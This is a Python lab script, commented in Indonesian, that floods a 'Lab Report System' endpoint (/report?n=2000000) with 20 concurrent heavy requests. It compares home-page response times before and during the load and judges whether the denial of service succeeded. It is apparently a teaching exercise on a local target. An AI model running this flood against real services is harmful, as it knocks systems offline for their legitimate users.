"""
load test untuk menguji DoS pada target Lab Report System.

cara menjalankan:
pip install requests
python big_load_test.py

konfigurasi BASE_URL:
- jika target dan attacker di mesin yang sama, gunakan "http://127.0.0.1:5000"
- jika attacker menggunakan VM atau mesin lain, ganti dengan "http://<IP-TARGET>:5000"
  (cek IP target menggunakan `ipconfig` di Windows atau `ip addr` di Linux)

tahapan pengujian:
1. mengukur response time halaman home sebelum serangan
2. mengirim request berat ke /report secara bersamaan
3. mengukur response time halaman home saat serangan berlangsung
4. menghitung jumlah request korban yang gagal atau mengalami timeout
5. membandingkan hasil sebelum dan selama serangan
"""

import time
import requests
import concurrent.futures

BASE_URL = "http://127.0.0.1:5000"

# pengaturan jumlah request dan batas waktu pengujian
N_ATTACK = 2_000_000      # jumlah angka yang diproses oleh server
JUMLAH_ATTACKER = 20      # jumlah request yang dikirim secara bersamaan
TIMEOUT_KORBAN = 5        # batas waktu respons untuk request korban (detik)
TIMEOUT_ATTACK = 90       # batas waktu untuk setiap request serangan (detik)


def ukur_home(timeout=TIMEOUT_KORBAN):
    """mengukur waktu respons halaman home dan mengembalikan waktu serta status."""
    start = time.time()
    try:
        r = requests.get(f"{BASE_URL}/", timeout=timeout)
        elapsed = time.time() - start
        return elapsed, r.status_code
    except requests.exceptions.Timeout:
        return timeout, "GAGAL (TIMEOUT)"
    except requests.exceptions.ConnectionError:
        return timeout, "GAGAL (CONNECTION ERROR)"


def serangan(n):
    """mengirim satu request dengan beban komputasi tinggi ke halaman /report."""
    start = time.time()
    try:
        requests.get(f"{BASE_URL}/report", params={"n": n}, timeout=TIMEOUT_ATTACK)
    except Exception as e:
        print(f"  [attack thread] error/timeout: {e}")
    return time.time() - start


def main():
    print("=" * 55)
    print("1. BASELINE — response time home page (normal)")
    print("=" * 55)
    baseline_times = []
    for i in range(3):
        elapsed, status = ukur_home()
        baseline_times.append(elapsed)
        print(f"  Request {i+1}: {elapsed:.3f} detik (status {status})")

    print()
    print("=" * 55)
    print(f"2. MELANCARKAN SERANGAN — {JUMLAH_ATTACKER} request bersamaan ke /report?n={N_ATTACK}")
    print("=" * 55)

    with concurrent.futures.ThreadPoolExecutor(max_workers=JUMLAH_ATTACKER + 5) as executor:
        attack_futures = [
            executor.submit(serangan, N_ATTACK) for _ in range(JUMLAH_ATTACKER)
        ]

        time.sleep(0.5)  # memberi waktu agar request serangan mulai diproses

        print(f"\n3. MENGUKUR response time home page DI TENGAH SERANGAN (timeout korban = {TIMEOUT_KORBAN} detik):")
        korban_times = []
        gagal_count = 0
        for i in range(5):
            elapsed, status = ukur_home()
            korban_times.append(elapsed)
            if "GAGAL" in str(status):
                gagal_count += 1
            print(f"  Request korban {i+1}: {elapsed:.3f} detik (status {status})")

        hasil_attack = [f.result() for f in attack_futures]

    print()
    print("=" * 55)
    print("RINGKASAN")
    print("=" * 55)
    print(f"Baseline rata-rata      : {sum(baseline_times)/len(baseline_times):.3f} detik")
    print(f"Korban rata-rata        : {sum(korban_times)/len(korban_times):.3f} detik")
    print(f"Korban GAGAL total      : {gagal_count} dari {len(korban_times)} request")
    print(f"Waktu tiap request attack: {[round(t, 2) for t in hasil_attack]} detik")
    print()
    if gagal_count > 0:
        print(">> HASIL: DoS BERHASIL TOTAL — sebagian request korban gagal/timeout sepenuhnya.")
    elif sum(korban_times)/len(korban_times) > sum(baseline_times)/len(baseline_times) * 3:
        print(">> HASIL: DoS BERHASIL SEBAGIAN — performa degradasi signifikan, belum sampai gagal total.")
    else:
        print(">> HASIL: Dampak belum signifikan — coba naikkan N_ATTACK atau JUMLAH_ATTACKER.")


if __name__ == "__main__":
    main()